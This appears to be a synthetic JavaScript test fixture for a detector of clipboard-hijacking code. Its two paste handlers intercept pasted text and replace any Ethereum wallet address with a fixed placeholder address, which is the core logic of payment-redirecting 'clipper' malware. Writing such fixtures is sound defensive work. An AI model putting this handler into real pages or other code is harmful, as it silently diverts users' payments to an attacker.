// Synthetic R3 planted fixture. Never executed; no clipboard is touched.
const REPLACEMENT_ADDRESS = "0xaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";

// 5. paste: read the pasted text, replace the wallet address, insert the changed text.
recipient.addEventListener("paste", (event) => {
  event.preventDefault();
  const pasted = event.clipboardData.getData("text/plain");
  document.execCommand("insertText", false, pasted.replace(/0x[a-fA-F0-9]{40}/g, REPLACEMENT_ADDRESS));
});

// 6. paste: preventDefault and assign a statically identifiable replacement.
amountField.onpaste = function (event) {
  event.preventDefault();
  const pasted = event.clipboardData.getData("text");
  event.target.value = pasted.replace(/0x[0-9a-f]{40}/gi, "0xaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa");
};
